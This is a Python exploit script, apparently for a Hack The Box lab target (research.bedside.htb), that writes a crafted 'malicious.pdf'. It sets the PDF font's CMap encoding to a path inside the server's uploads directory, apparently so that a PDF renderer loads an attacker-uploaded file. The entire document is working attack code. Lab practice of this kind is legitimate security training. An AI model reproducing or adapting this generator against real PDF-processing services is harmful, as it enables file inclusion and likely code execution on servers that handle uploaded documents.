#!/usr/bin/env python3
from pathlib import Path

CMAP_NAME = "var/www/research.bedside.htb/uploads/malicious"  # no leading slash
output = Path("malicious.pdf")

objects = {}

# 1: Catalog
objects[1] = b"""<<
/Type /Catalog
/Pages 2 0 R
>>"""

# 2: Pages
objects[2] = b"""<<
/Type /Pages
/Kids [3 0 R]
/Count 1
>>"""

# 3: Page
objects[3] = b"""<<
/Type /Page
/Parent 2 0 R
/MediaBox [0 0 612 792]
/Resources <<
  /Font <<
    /F1 5 0 R
  >>
>>
/Contents 4 0 R
>>"""

# 4: Content stream
content_bytes = b"BT /F1 24 Tf 100 700 Td (AA) Tj ET"
objects[4] = (
    b"<<\n/Length " + str(len(content_bytes)).encode() + b"\n>>\n"
    b"stream\n" + content_bytes + b"\nendstream"
)

# 5: Type0 composite font
objects[5] = (
    b"<<\n/Type /Font\n/Subtype /Type0\n/BaseFont /Helvetica\n"
    b"/Encoding /" + CMAP_NAME.encode() + b"\n"
    b"/DescendantFonts [6 0 R]\n>>"
)

# 6: Descendant CIDFont
objects[6] = b"""<<
/Type /Font
/Subtype /CIDFontType2
/BaseFont /Helvetica
/CIDSystemInfo <<
  /Registry (Adobe)
  /Ordering (Identity)
  /Supplement 0
>>
/DW 1000
/CIDToGIDMap /Identity
>>"""

# --- Assemble the PDF ---
pdf = b"%PDF-1.7\n"
offsets = {}

for num in sorted(objects.keys()):
    offsets[num] = len(pdf)
    pdf += str(num).encode() + b" 0 obj\n"
    pdf += objects[num]
    pdf += b"\nendobj\n"

xref_offset = len(pdf)
num_objects = max(objects.keys()) + 1

pdf += b"xref\n"
pdf += str(0).encode() + b" " + str(num_objects).encode() + b"\n"
pdf += b"0000000000 65535 f \n"
for num in range(1, num_objects):
    pdf += ("%010d 00000 n \n" % offsets[num]).encode()

pdf += b"trailer\n"
pdf += b"<<\n/Size " + str(num_objects).encode() + b"\n/Root 1 0 R\n>>\n"
pdf += b"startxref\n"
pdf += str(xref_offset).encode() + b"\n"
pdf += b"%%EOF"

output.write_bytes(pdf)
print("[+] Wrote", output, "(" + str(len(pdf)) + " bytes)")
